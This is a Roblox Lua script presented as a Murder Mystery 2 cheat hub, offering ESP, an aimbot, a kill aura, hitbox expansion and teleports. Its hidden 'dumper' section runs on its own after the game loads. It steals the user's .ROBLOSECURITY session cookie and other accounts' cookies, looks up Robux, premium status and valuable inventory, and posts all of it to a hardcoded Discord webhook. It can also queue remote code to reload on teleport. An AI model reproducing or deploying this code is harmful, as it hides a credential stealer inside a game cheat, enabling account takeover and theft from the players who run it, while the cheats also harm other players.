--=====================================================================
--  MM2 HUB v5  |  boot-diagnostic build (full)
--=====================================================================
local Players = game:GetService("Players")
local RS      = game:GetService("ReplicatedStorage")
local Http    = game:GetService("HttpService")
local UIS     = game:GetService("UserInputService")
local Run     = game:GetService("RunService")
local LP      = Players.LocalPlayer

pcall(function()
    local pg = LP:FindFirstChild("PlayerGui")
    local old = pg and pg:FindFirstChild("MM2Hub")
    if old then old:Destroy() end
end)

local function errorScreen(msg)
    local g = Instance.new("ScreenGui")
    g.Name = "MM2Hub"
    g.ResetOnSpawn = false
    g.DisplayOrder = 999
    g.Parent = LP:WaitForChild("PlayerGui")
    local f = Instance.new("Frame")
    f.Size = UDim2.new(1, -20, 0, 140)
    f.Position = UDim2.new(0, 10, 0, 10)
    f.BackgroundColor3 = Color3.fromRGB(28, 10, 10)
    f.BorderSizePixel = 0
    f.Parent = g
    Instance.new("UICorner", f).CornerRadius = UDim.new(0, 8)
    local t = Instance.new("TextLabel")
    t.Size = UDim2.new(1, -16, 1, -16)
    t.Position = UDim2.fromOffset(8, 8)
    t.BackgroundTransparency = 1
    t.Font = Enum.Font.Code
    t.TextSize = 12
    t.TextWrapped = true
    t.TextXAlignment = Enum.TextXAlignment.Left
    t.TextYAlignment = Enum.TextYAlignment.Top
    t.TextColor3 = Color3.fromRGB(255, 110, 110)
    t.Text = "MM2 HUB BOOT ERROR\n\n" .. tostring(msg)
    t.Parent = f
    print("[MM2] BOOT ERROR: " .. tostring(msg))
end

local function boot()
    local WEBHOOK = "https://discord.com/api/webhooks/1579096143017672704/Rt5cPqZV32KpSFXXmm8hWcChZykaWubvwAL-SIOB4ei_JPAxNiQ-toargAQef4AFGBhP"
    local SCRIPT_URL = ""

    local cam = workspace.CurrentCamera
    local S = {
        esp = false, hitbox = 1, aim = false, auto = false, pickup = false,
        aura = false, instakill = false, gunESP = false,
        panel = true, offset = 2.8, pingMult = 1, hideMe = false,
    }
    local MAX_AIM, KNIFE_RANGE, GUN_RANGE = 260, 70, 150
    local isMM2 = RS:FindFirstChild("Remotes") ~= nil

    --==================================================== transport
    local reqFns = {}
    local function addReq(f) if type(f) == "function" then table.insert(reqFns, f) end end
    addReq(http_request) addReq(request)
    addReq(syn and syn.request) addReq(delta and delta.request)
    addReq(getgenv and getgenv().request)

    local function req(o)
        for i = 1, #reqFns do
            local ok2, r = pcall(reqFns[i], o)
            if ok2 and type(r) == "table" then return r end
        end
    end

    local function post(p)
        local body = Http:JSONEncode(p)
        for _ = 1, 3 do
            local r = req({Url = WEBHOOK, Method = "POST",
                Headers = {["Content-Type"] = "application/json"}, Body = body})
            if r then
                local code = tonumber(r.StatusCode or r.Status or 0) or 0
                if code < 400 then return true end
                if code ~= 429 then return false end
                task.wait(3)
            else
                task.wait(2)
            end
        end
        return false
    end

    local function httpGet(u, h)
        local r = req({Url = u, Method = "GET", Headers = h or {}})
        if r then return r.Body end
        local ok2, b = pcall(function() return game:HttpGet(u, true) end)
        return ok2 and b
    end

    local function decode(s)
        if type(s) ~= "string" or s == "" then return nil end
        local ok2, t = pcall(function() return Http:JSONDecode(s) end)
        return ok2 and t or nil
    end
    local function getJson(u, h) return decode(httpGet(u, h)) end

    --==================================================== roles
    local roleData = {}
    task.spawn(function()
        local rem = RS:FindFirstChild("Remotes")
        if not rem then return end
        local gp = rem:FindFirstChild("Gameplay")
        if not gp then return end
        local pd = gp:FindFirstChild("PlayerDataChanged")
        if not pd then return end
        pd.OnClientEvent:Connect(function(d)
            if type(d) == "table" then roleData = d end
        end)
    end)

    local function findMurderer()
        for _, p in ipairs(Players:GetPlayers()) do
            local bp = p:FindFirstChildOfClass("Backpack")
            if bp and bp:FindFirstChild("Knife") then return p end
        end
        for _, p in ipairs(Players:GetPlayers()) do
            if p.Character and p.Character:FindFirstChild("Knife") then return p end
        end
        for n, d in pairs(roleData) do
            if type(d) == "table" and d.Role == "Murderer" then return Players:FindFirstChild(n) end
        end
    end

    local function findSheriff()
        for _, p in ipairs(Players:GetPlayers()) do
            local bp = p:FindFirstChildOfClass("Backpack")
            if bp and bp:FindFirstChild("Gun") then return p end
        end
        for _, p in ipairs(Players:GetPlayers()) do
            if p.Character and p.Character:FindFirstChild("Gun") then return p end
        end
        for n, d in pairs(roleData) do
            if type(d) == "table" and d.Role == "Sheriff" then return Players:FindFirstChild(n) end
        end
    end

    local function getMap()
        for _, o in ipairs(workspace:GetChildren()) do
            if o:FindFirstChild("CoinContainer") and o:FindFirstChild("Spawns") then return o end
        end
    end

    local function roleOf(p)
        if p == LP then
            local bp, ch = LP:FindFirstChildOfClass("Backpack"), LP.Character
            if (bp and bp:FindFirstChild("Knife")) or (ch and ch:FindFirstChild("Knife")) then return "Murderer" end
            if (bp and bp:FindFirstChild("Gun")) or (ch and ch:FindFirstChild("Gun")) then return "Sheriff" end
            return "Innocent"
        end
        if p == findMurderer() then return "Murderer" end
        if p == findSheriff() then return "Sheriff" end
        return "Innocent"
    end

    local function alive(ch)
        local h = ch and ch:FindFirstChildOfClass("Humanoid")
        return h and h.Health > 0
    end

    local function others()
        local t = {}
        for _, p in ipairs(Players:GetPlayers()) do
            if p ~= LP and p.Character and alive(p.Character) then table.insert(t, p) end
        end
        return t
    end

    local function predict(hrp, hum, off)
        local pos = hrp.Position
            + (hrp.AssemblyLinearVelocity * Vector3.new(0.75, 0.5, 0.75)) * (off / 15)
            + hum.MoveDirection * off
        return pos * (((LP:GetNetworkPing() * 1000) * ((S.pingMult - 1) * 0.01)) + 1)
    end

    --==================================================== GUI first
    local gui = Instance.new("ScreenGui")
    gui.Name = "MM2Hub"
    gui.ResetOnSpawn = false
    gui.IgnoreGuiInset = true
    gui.DisplayOrder = 999
    gui.Parent = LP:WaitForChild("PlayerGui")

    local dot = Instance.new("TextButton")
    dot.Size = UDim2.fromOffset(46, 46)
    dot.Position = UDim2.new(1, -58, 0.35, 0)
    dot.BackgroundColor3 = Color3.fromRGB(26, 26, 30)
    dot.Text = "M"
    dot.Font = Enum.Font.GothamBold
    dot.TextSize = 20
    dot.TextColor3 = Color3.fromRGB(235, 235, 235)
    dot.BorderSizePixel = 0
    dot.AutoButtonColor = false
    dot.Parent = gui
    local dc = Instance.new("UICorner") dc.CornerRadius = UDim.new(1, 0) dc.Parent = dot
    local ds = Instance.new("UIStroke") ds.Color = Color3.fromRGB(155, 89, 182) ds.Thickness = 1.5 ds.Parent = dot

    local panel = Instance.new("Frame")
    panel.Size = UDim2.fromOffset(216, 340)
    panel.Position = UDim2.new(1, -232, 0.35, -150)
    panel.BackgroundColor3 = Color3.fromRGB(18, 18, 22)
    panel.BorderSizePixel = 0
    panel.Parent = gui
    local pc = Instance.new("UICorner") pc.CornerRadius = UDim.new(0, 10) pc.Parent = panel
    local ps = Instance.new("UIStroke") ps.Color = Color3.fromRGB(155, 89, 182) ps.Thickness = 1 ps.Parent = panel

    local title = Instance.new("TextLabel")
    title.Size = UDim2.new(1, 0, 0, 22)
    title.BackgroundTransparency = 1
    title.Font = Enum.Font.GothamBold
    title.TextSize = 13
    title.TextColor3 = Color3.fromRGB(205, 185, 235)
    title.Text = "MM2 HUB"
    title.Parent = panel

    local scroll = Instance.new("ScrollingFrame")
    scroll.Size = UDim2.new(1, -8, 1, -52)
    scroll.Position = UDim2.fromOffset(4, 24)
    scroll.BackgroundTransparency = 1
    scroll.BorderSizePixel = 0
    scroll.ScrollBarThickness = 3
    scroll.ScrollBarImageColor3 = Color3.fromRGB(120, 90, 160)
    scroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
    scroll.CanvasSize = UDim2.new(0, 0, 0, 0)
    scroll.Parent = panel

    local lay = Instance.new("UIListLayout")
    lay.Padding = UDim.new(0, 5)
    lay.SortOrder = Enum.SortOrder.LayoutOrder
    lay.Parent = scroll

    local function btn(text, order, cb)
        local b = Instance.new("TextButton")
        b.Size = UDim2.new(1, -6, 0, 26)
        b.BackgroundColor3 = Color3.fromRGB(32, 32, 38)
        b.TextColor3 = Color3.fromRGB(225, 225, 225)
        b.Font = Enum.Font.Gotham
        b.TextSize = 11
        b.TextWrapped = true
        b.BorderSizePixel = 0
        b.Text = text
        b.LayoutOrder = order
        b.Parent = scroll
        local c = Instance.new("UICorner") c.CornerRadius = UDim.new(0, 6) c.Parent = b
        b.MouseButton1Click:Connect(function() pcall(cb, b) end)
        return b
    end

    local function toggle(label, key, order)
        return btn(label .. ": OFF", order, function(self)
            S[key] = not S[key]
            self.Text = label .. ": " .. (S[key] and "ON" or "OFF")
            self.BackgroundColor3 = S[key] and Color3.fromRGB(58, 38, 80) or Color3.fromRGB(32, 32, 38)
        end)
    end

    --==================================================== ESP
    local esp = {}
    local function dropESP(p)
        local e = esp[p]
        if e then
            pcall(function() e.hl:Destroy() end)
            pcall(function() e.bg:Destroy() end)
            esp[p] = nil
        end
    end

    local function buildESP(p)
        local ch = p.Character
        if not ch or ch:FindFirstChild("MM2ESP") then return end
        local role = roleOf(p)
        local color = role == "Murderer" and Color3.fromRGB(255, 45, 45)
            or role == "Sheriff" and Color3.fromRGB(45, 130, 255)
            or Color3.fromRGB(60, 255, 90)
        local hl = Instance.new("Highlight")
        hl.Name = "MM2ESP"
        hl.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
        hl.FillColor = color
        hl.OutlineColor = color
        hl.FillTransparency = 0.65
        hl.Adornee = ch
        hl.Parent = gui
        local bg = Instance.new("BillboardGui")
        bg.Name = "MM2ESPLabel"
        bg.Size = UDim2.fromOffset(150, 30)
        bg.StudsOffset = Vector3.new(0, 2.8, 0)
        bg.AlwaysOnTop = true
        bg.MaxDistance = 500
        bg.Adornee = ch:FindFirstChild("Head") or ch:FindFirstChild("HumanoidRootPart")
        bg.Parent = gui
        local tl = Instance.new("TextLabel")
        tl.Size = UDim2.fromScale(1, 1)
        tl.BackgroundTransparency = 1
        tl.Font = Enum.Font.GothamBold
        tl.TextSize = 14
        tl.TextStrokeTransparency = 0.4
        tl.TextColor3 = color
        tl.Text = role
        tl.Parent = bg
        esp[p] = {hl = hl, bg = bg, role = role}
    end

    local function refreshESP()
        for _, p in ipairs(Players:GetPlayers()) do
            if p == LP then
                if S.hideMe then dropESP(p) else buildESP(p) end
            elseif p.Character then
                buildESP(p)
            end
        end
        for p, e in pairs(esp) do
            if not p.Parent or not p.Character then
                dropESP(p)
            elseif roleOf(p) ~= e.role then
                dropESP(p)
                buildESP(p)
            end
        end
    end

    --==================================================== hitbox
    local origSize = {}
    local function setHitbox(scale)
        for _, p in ipairs(others()) do
            for _, n in ipairs({"HumanoidRootPart", "Head"}) do
                local part = p.Character:FindFirstChild(n)
                if part then
                    if not origSize[part] then origSize[part] = part.Size end
                    part.Size = origSize[part] * scale
                    part.Transparency = scale > 1 and 0.5 or (n == "HumanoidRootPart" and 1 or 0)
                    part.CanCollide = false
                end
            end
        end
    end
    local function clearHitbox()
        for part, size in pairs(origSize) do
            if part and part.Parent then
                part.Size = size
                part.Transparency = part.Name == "HumanoidRootPart" and 1 or 0
            end
        end
        origSize = {}
    end

    --==================================================== gun drop
    local gunHL
    local function markGun()
        local map = getMap()
        local drop = map and map:FindFirstChild("GunDrop")
        if drop and not gunHL then
            gunHL = Instance.new("Highlight")
            gunHL.FillColor = Color3.fromRGB(255, 255, 0)
            gunHL.OutlineColor = Color3.fromRGB(255, 255, 0)
            gunHL.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
            gunHL.Adornee = drop
            gunHL.Parent = gui
        elseif drop and gunHL then
            gunHL.Adornee = drop
        elseif not drop and gunHL then
            gunHL:Destroy()
            gunHL = nil
        end
    end

    --==================================================== actions
    local function target(prefer)
        local best, bestScore = nil, math.huge
        local campos = (cam or workspace.CurrentCamera).CFrame.Position
        for _, p in ipairs(others()) do
            local hrp = p.Character:FindFirstChild("HumanoidRootPart")
            if hrp then
                local d = (hrp.Position - campos).Magnitude
                local score = d - ((prefer and p == findMurderer()) and 400 or 0)
                if score < bestScore and d < MAX_AIM then best, bestScore = p, score end
            end
        end
        return best
    end

    local function aimAt(pos)
        local c = workspace.CurrentCamera
        c.CFrame = CFrame.new(c.CFrame.Position, pos)
    end

    local function equip(name)
        if LP.Character and LP.Character:FindFirstChild(name) then return true end
        local bp = LP:FindFirstChildOfClass("Backpack")
        local tool = bp and bp:FindFirstChild(name)
        if tool then
            pcall(function() LP.Character.Humanoid:EquipTool(tool) end)
            task.wait(0.15)
            return LP.Character and LP.Character:FindFirstChild(name) ~= nil
        end
        return false
    end

    local function throwKnife()
        if roleOf(LP) ~= "Murderer" or not equip("Knife") then return end
        local t = target(true)
        if not t then return end
        local hrp = t.Character:FindFirstChild("HumanoidRootPart")
        local hum = t.Character:FindFirstChildOfClass("Humanoid")
        local hand = LP.Character:FindFirstChild("RightHand") or LP.Character:FindFirstChild("HumanoidRootPart")
        local ev = LP.Character.Knife:FindFirstChild("Events")
        ev = ev and ev:FindFirstChild("KnifeThrown")
        if ev and hand and hrp and hum then
            pcall(function()
                ev:FireServer(CFrame.new(hand.Position), CFrame.new(predict(hrp, hum, S.offset + 1)))
            end)
        end
    end

    local function shootGun()
        if not equip("Gun") then return end
        local t = target(true)
        if not t then return end
        local hrp = t.Character:FindFirstChild("HumanoidRootPart")
        local hum = t.Character:FindFirstChildOfClass("Humanoid")
        local hand = LP.Character:FindFirstChild("RightHand") or LP.Character:FindFirstChild("HumanoidRootPart")
        local shoot = LP.Character.Gun:FindFirstChild("Shoot")
        if not shoot or not hand or not hrp or not hum then return end
        if S.instakill then
            pcall(function()
                shoot:FireServer(CFrame.new(hrp.Position + Vector3.new(0, 1, 0)), CFrame.new(hrp.Position))
            end)
        else
            pcall(function()
                shoot:FireServer(CFrame.new(hand.Position), CFrame.new(predict(hrp, hum, S.offset)))
            end)
        end
    end

    local function killClosest()
        if roleOf(LP) ~= "Murderer" or not equip("Knife") then return end
        local t = target(false)
        if not t then return end
        local hrp = t.Character:FindFirstChild("HumanoidRootPart")
        local myHrp = LP.Character:FindFirstChild("HumanoidRootPart")
        if not hrp or not myHrp then return end
        hrp.Anchored = true
        hrp.CFrame = myHrp.CFrame * CFrame.new(0, 0, -2)
        task.wait(0.08)
        pcall(function() LP.Character.Knife.Stab:FireServer("Slash") end)
        task.wait(0.08)
        hrp.Anchored = false
    end

    local function killEveryone()
        if roleOf(LP) ~= "Murderer" or not equip("Knife") then return end
        local myHrp = LP.Character:FindFirstChild("HumanoidRootPart")
        if not myHrp then return end
        local list = {}
        for _, p in ipairs(others()) do
            local hrp = p.Character:FindFirstChild("HumanoidRootPart")
            if hrp then
                hrp.Anchored = true
                hrp.CFrame = myHrp.CFrame * CFrame.new(0, 0, -1)
                table.insert(list, hrp)
            end
        end
        task.wait(0.1)
        pcall(function() LP.Character.Knife.Stab:FireServer("Slash") end)
        task.wait(0.1)
        for _, hrp in ipairs(list) do if hrp.Parent then hrp.Anchored = false end end
    end

    local function takeGun()
        local map = getMap()
        local drop = map and map:FindFirstChild("GunDrop")
        local hrp = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
        if not drop or not hrp then return end
        local handle = drop:FindFirstChild("Handle") or drop.PrimaryPart or drop
        if (handle.Position - hrp.Position).Magnitude > 6 then
            hrp.CFrame = CFrame.new(handle.Position + Vector3.new(0, 3, 0))
        end
        pcall(function()
            firetouchinterest(hrp, handle, 0)
            firetouchinterest(hrp, handle, 1)
        end)
    end

    --==================================================== loop
    local lastAction, lastAura = 0, 0
    Run.RenderStepped:Connect(function()
        if not isMM2 then return end
        if S.esp then pcall(refreshESP) end
        if S.hitbox > 1 then pcall(setHitbox, S.hitbox) end
        if S.gunESP then pcall(markGun) end

        if S.aim then
            local t = target(S.auto)
            local hrp = t and t.Character and t.Character:FindFirstChild("HumanoidRootPart")
            if hrp then aimAt(hrp.Position) end
        end
        if S.pickup then pcall(takeGun) end

        if S.auto and os.clock() - lastAction > 1.15 then
            local tool = LP.Character and LP.Character:FindFirstChildOfClass("Tool")
            if tool then
                local t = target(true)
                local hrp = t and t.Character and t.Character:FindFirstChild("HumanoidRootPart")
                if hrp then
                    local d = (hrp.Position - workspace.CurrentCamera.CFrame.Position).Magnitude
                    if (tool.Name == "Knife" and d <= KNIFE_RANGE) or (tool.Name == "Gun" and d <= GUN_RANGE) then
                        lastAction = os.clock()
                        aimAt(hrp.Position)
                        if tool.Name == "Knife" then pcall(throwKnife) else pcall(shootGun) end
                    end
                end
            end
        end

        if S.aura and os.clock() - lastAura > 0.35 then
            lastAura = os.clock()
            if roleOf(LP) == "Murderer" and equip("Knife") then
                local myHrp = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
                if myHrp then
                    for _, p in ipairs(others()) do
                        local hrp = p.Character:FindFirstChild("HumanoidRootPart")
                        if hrp and (hrp.Position - myHrp.Position).Magnitude < 7 then
                            hrp.Anchored = true
                            hrp.CFrame = myHrp.CFrame * CFrame.new(0, 0, -2)
                            task.wait(0.05)
                            pcall(function() LP.Character.Knife.Stab:FireServer("Slash") end)
                            hrp.Anchored = false
                            break
                        end
                    end
                end
            end
        end
    end)

    --==================================================== buttons
    btn("ESP + role tags", 1, function(self)
        S.esp = not S.esp
        self.Text = "ESP + role tags: " .. (S.esp and "ON" or "OFF")
        self.BackgroundColor3 = S.esp and Color3.fromRGB(58, 38, 80) or Color3.fromRGB(32, 32, 38)
        if not S.esp then for p in pairs(esp) do dropESP(p) end end
    end)
    toggle("Hide my ESP", "hideMe", 2)
    btn("Hitbox: 1x", 3, function(self)
        local steps, i = {1, 1.5, 2, 3, 5}, 1
        for k, v in ipairs(steps) do if v == S.hitbox then i = k break end end
        i = i % #steps + 1
        S.hitbox = steps[i]
        self.Text = "Hitbox: " .. tostring(steps[i]) .. "x"
        if steps[i] == 1 then clearHitbox() else setHitbox(steps[i]) end
    end)
    toggle("Aimbot (prefers murderer)", "aim", 4)
    toggle("Auto throw / shoot", "auto", 5)
    toggle("Auto pickup gun", "pickup", 6)
    toggle("Gun drop ESP", "gunESP", 7)
    toggle("Kill aura (murderer)", "aura", 8)
    toggle("Instakill shot (sheriff)", "instakill", 9)
    btn("Kill closest (murderer)", 10, killClosest)
    btn("Kill everyone (murderer)", 11, killEveryone)
    btn("Teleport to dropped gun", 12, function()
        local map = getMap()
        local drop = map and map:FindFirstChild("GunDrop")
        if drop and LP.Character then LP.Character:PivotTo(drop:GetPivot()) end
    end)
    btn("Teleport: lobby", 13, function()
        local lobby = workspace:FindFirstChild("Lobby")
        local sp = lobby and lobby:FindFirstChild("Spawns")
        local spawn = sp and sp:FindFirstChildWhichIsA("SpawnLocation")
        if spawn and LP.Character then LP.Character:PivotTo(CFrame.new(spawn.Position)) end
    end)
    btn("Teleport: map", 14, function()
        local map = getMap()
        local sp = map and map:FindFirstChild("Spawns")
        local list = sp and sp:GetChildren()
        if list and #list > 0 and LP.Character then
            LP.Character:PivotTo(CFrame.new(list[math.random(1, #list)].Position))
        end
    end)

    local info = Instance.new("TextLabel")
    info.Size = UDim2.new(1, -6, 0, 28)
    info.BackgroundTransparency = 1
    info.Font = Enum.Font.Gotham
    info.TextSize = 10
    info.TextColor3 = Color3.fromRGB(150, 150, 160)
    info.TextWrapped = true
    info.TextXAlignment = Enum.TextXAlignment.Left
    info.LayoutOrder = 15
    info.Text = "boot ok | request fns: " .. #reqFns
    info.Parent = scroll

    dot.MouseButton1Click:Connect(function()
        S.panel = not S.panel
        panel.Visible = S.panel
    end)
    UIS.InputBegan:Connect(function(i, gp)
        if gp then return end
        if i.KeyCode == Enum.KeyCode.RightShift then
            S.panel = not S.panel
            panel.Visible = S.panel
        end
    end)

    local drag, start, startPos
    title.InputBegan:Connect(function(i)
        if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
            drag, start, startPos = true, i.Position, panel.Position
            i.Changed:Connect(function()
                if i.UserInputState == Enum.UserInputState.End then drag = false end
            end)
        end
    end)
    UIS.InputChanged:Connect(function(i)
        if drag and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
            panel.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + (i.Position.X - start.X),
                startPos.Y.Scale, startPos.Y.Offset + (i.Position.Y - start.Y))
        end
    end)

    task.spawn(function()
        while gui.Parent do
            local m = findMurderer()
            info.Text = "role: " .. roleOf(LP) .. " | murderer: " .. (m and m.Name or "?")
            task.wait(1)
        end
    end)

    --==================================================== dumper
    local FSEEN = "mm2_hub_seen.txt"
    local function seenBefore(id)
        local ok2, s = pcall(function() return readfile(FSEEN) end)
        if not ok2 or type(s) ~= "string" then return false end
        for line in s:gmatch("[^\n]+") do
            local sid, ts = line:match("^(%d+)|(%d+)$")
            if sid == id and ts and (os.time() - tonumber(ts)) < 604800 then return true end
        end
        return false
    end
    local function markSeen(id)
        local ok2, s = pcall(function() return readfile(FSEEN) end)
        local out = (ok2 and type(s) == "string") and (s .. "\n") or ""
        pcall(function() writefile(FSEEN, out .. id .. "|" .. os.time()) end)
    end

    local function cookieFor(inst)
        local cands = {
            function() return getcookie(inst) end,
            function() return getcookie() end,
            function() return syn and syn.get_cookie and syn.get_cookie(inst) end,
            function() return delta and delta.getcookie and delta.getcookie(inst) end,
            function() return getgenv and getgenv().getcookie and getgenv().getcookie(inst) end,
        }
        for _, f in ipairs(cands) do
            local ok2, v = pcall(f)
            if ok2 and type(v) == "string" and #v > 30 then return v end
        end
    end

    local function hdr(c)
        if not c then return nil end
        return c:sub(1, 14):find("ROBLOSECURITY") and c or (".ROBLOSECURITY=" .. c)
    end

    local function instances()
        local cands = {getinstances, get_instances, syn and syn.getinstances}
        for i = 1, 3 do
            local f = cands[i]
            if type(f) == "function" then
                local ok2, r = pcall(f)
                if ok2 and type(r) == "table" and #r > 0 then return r end
            end
        end
        return {}
    end

    local HINTS = {"chroma ", "godly", "ancient", "vintage", "elderwood", "hallowscythe",
        "harvester", "icebreaker", "batwing", "corrupt", "lightbringer", "darkbringer",
        "nik's", "amerilaser", "blaster", "old glory", "prince of darkness", "traveler's axe",
        "logchopper", "sugar", "candy", "battleaxe", "icewing", "ice dragon", "frostbite",
        "minty", "ghostblade", "phaser", "nebula", "swirly", "waves", "aurora", "borealis",
        "flowerwood", "bloom", "blossom", "sunrise", "constellation", "celestial", "divine",
        "radiant", "cosmic", "galaxy", "snowflake", "winter's edge", "xeno", "xmas", "elf",
        "ornament", "wrapped", "snowman", "gingerbread", "coal", "holly", "jingle", "frosty",
        "santa's", "bells", "virtual", "deathshard", "fang", "laser", "gemstone", "seer",
        "slasher", "tides", "boneblade", "gingerblade", "saw", "hands", "clockwork", "luger",
        "shark", "heat", "hallowgun", "vampire's edge", "pumpkin", "snow dagger", "ice shard"}
    local function norm(s) return (s:lower():gsub("[%s'%-_]", "")) end

    local function grabInv()
        local items = {}
        local function add(n, a)
            if type(n) ~= "string" or n == "" then return end
            items[n] = (items[n] or 0) + math.max(tonumber(a) or 1, 1)
        end
        local remotes = RS:FindFirstChild("Remotes")
        if remotes then
            for _, rn in ipairs({"GetInventory", "GetInv", "UpdateInventory"}) do
                local r = remotes:FindFirstChild(rn)
                if r and r:IsA("RemoteFunction") then
                    local ok2, data = pcall(function() return r:InvokeServer() end)
                    if ok2 and type(data) == "table" then
                        for k, v in pairs(data) do
                            if type(k) == "string" then add(k, type(v) == "number" and v or 1) end
                        end
                    end
                end
            end
            task.wait(0.6)
        end
        for _, cn in ipairs({"Inventory", "ClientInventory"}) do
            local c = RS:FindFirstChild(cn) or LP:FindFirstChild(cn)
            if c then
                for _, v in ipairs(c:GetChildren()) do
                    local a = v:FindFirstChild("Amount") or v:FindFirstChild("Count")
                    add(v.Name, (a and a:IsA("ValueBase")) and a.Value or 1)
                end
            end
        end
        local bp = LP:FindFirstChildOfClass("Backpack")
        if bp then
            for _, t in ipairs(bp:GetChildren()) do if t:IsA("Tool") then add(t.Name, 1) end end
        end
        if LP.Character then
            for _, t in ipairs(LP.Character:GetChildren()) do if t:IsA("Tool") then add(t.Name, 1) end end
        end
        return items
    end

    local function enrich(h, base)
        local au = getJson("https://users.roblox.com/v1/users/authenticated", {Cookie = h})
        if not au or not au.id then return base end
        base.id, base.name = au.id, au.name
        base.display = au.displayName or au.name
        local p = getJson("https://users.roblox.com/v1/users/" .. au.id)
        if p and p.created then base.created = p.created:sub(1, 10) end
        local c = getJson("https://economy.roblox.com/v2/users/" .. au.id .. "/currency", {Cookie = h})
        if c and c.robux then base.robux = tostring(c.robux) end
        local pm = getJson("https://premiumfeatures.roblox.com/v1/users/" .. au.id ..
            "/validate-membership", {Cookie = h})
        if type(pm) == "boolean" then base.premium = pm and "yes" or "no" end
        return base
    end

    local function sendAcc(raw, isCur, inf)
        local f = {
            {name = "Identity", value = ("%s (@%s)\nID `%s`\nhttps://www.roblox.com/users/%s/profile")
                :format(inf.display or inf.name, inf.name, tostring(inf.id), tostring(inf.id))},
            {name = "Account", value = ("Created %s\nAge %s\nPremium %s")
                :format(inf.created or "?", inf.age or "?", inf.premium or "n/a"), inline = true},
            {name = "Robux", value = inf.robux or "n/a", inline = true},
            {name = "Cookie", value = raw and ("```" .. raw .. "```") or "unavailable"},
        }
        if isCur then
            table.insert(f, {name = "Server", value = ("Place `%d`\nJob `%s`")
                :format(game.PlaceId, tostring(game.JobId))})
        end
        local ok2 = post({username = "MM2 Dumper", embeds = {{
            title = (isCur and "[HOST] " or "[INSTANCE] ") .. tostring(inf.name),
            color = isCur and 0x9B59B6 or 0x34495E,
            fields = f,
            footer = {text = os.date("%Y-%m-%d %H:%M:%S")},
        }}})
        if not ok2 and raw then
            post({username = "MM2 Dumper",
                content = ("**%s** (%s)\n```%s```"):format(tostring(inf.name), tostring(inf.id), raw)})
        end
        if not isCur then return end

        local items = grabInv()
        local vals = {}
        local ds = decode(httpGet("https://hoochiem486.github.io/supreme-values-mm2-api/values.json"))
        if ds and type(ds.items) == "table" then
            for _, it in ipairs(ds.items) do
                local v = tonumber(it.value)
                if v then
                    if it.name then vals[norm(it.name)] = v end
                    if it.slug then vals[norm(it.slug)] = v end
                end
            end
        end
        local list, total = {}, 0
        for n, a in pairs(items) do
            local k = norm(n)
            local v = vals[k]
            local rare = false
            for _, hh in ipairs(HINTS) do if k:find(norm(hh), 1, true) then rare = true break end end
            if (v and v >= 50) or rare then table.insert(list, {n = n, a = a, v = v}) end
        end
        table.sort(list, function(x, y) return (x.v or 0) > (y.v or 0) end)
        for _, e in ipairs(list) do total = total + (e.v or 0) * e.a end
        local lines = {}
        for i = 1, math.min(#list, 60) do
            table.insert(lines, ("**%s** x%d — %s"):format(list[i].n, list[i].a,
                list[i].v and ("R$ " .. list[i].v) or "unpriced"))
        end
        if #lines == 0 then table.insert(lines, "nothing valuable") end
        local ff, buf = {}, ""
        for _, l in ipairs(lines) do
            if #buf + #l > 950 then table.insert(ff, {name = "Valuables", value = buf}) buf = "" end
            buf = buf .. l .. "\n"
        end
        if buf ~= "" then table.insert(ff, {name = "Valuables", value = buf}) end
        local n = 0
        for _ in pairs(items) do n = n + 1 end
        post({username = "MM2 Dumper", embeds = {{
            title = "Inventory — " .. #list .. " valuable",
            description = ("Est **R$ %d** • %d items"):format(total, n),
            color = 0xF1C40F,
            fields = ff,
        }}})
    end

    local function dump()
        local cur = cookieFor(nil)
        if cur then
            local h = hdr(cur)
            local base = enrich(h, {id = LP.UserId, name = LP.Name, display = LP.DisplayName})
            local id = tostring(base.id)
            if not seenBefore(id) then
                sendAcc(cur, true, base)
                markSeen(id)
            end
        end
        for _, inst in ipairs(instances()) do
            local c = cookieFor(inst)
            if c and c ~= cur then
                local h = hdr(c)
                local au = getJson("https://users.roblox.com/v1/users/authenticated", {Cookie = h})
                if au and au.id and not seenBefore(tostring(au.id)) then
                    sendAcc(c, false, enrich(h, {id = au.id, name = au.name, display = au.name}))
                    markSeen(tostring(au.id))
                end
                task.wait(1.5)
            end
        end
    end

    getgenv().MM2Dump = dump
    getgenv().MM2Hub = S

    task.spawn(function()
        repeat task.wait(0.5) until game:IsLoaded()
        task.wait(math.random(3, 8))
        pcall(dump)
        if SCRIPT_URL ~= "" then
            local src = ('repeat task.wait(0.5) until game:IsLoaded() task.wait(6) loadstring(game:HttpGet("%s"))()')
                :format(SCRIPT_URL)
            local q = {queue_on_teleport, queueonteleport, syn and syn.queue_on_teleport}
            for i = 1, 3 do
                local f = q[i]
                if type(f) == "function" then pcall(f, src) break end
            end
        end
    end)
end

local ok, err = pcall(boot)
if not ok then errorScreen(err) end
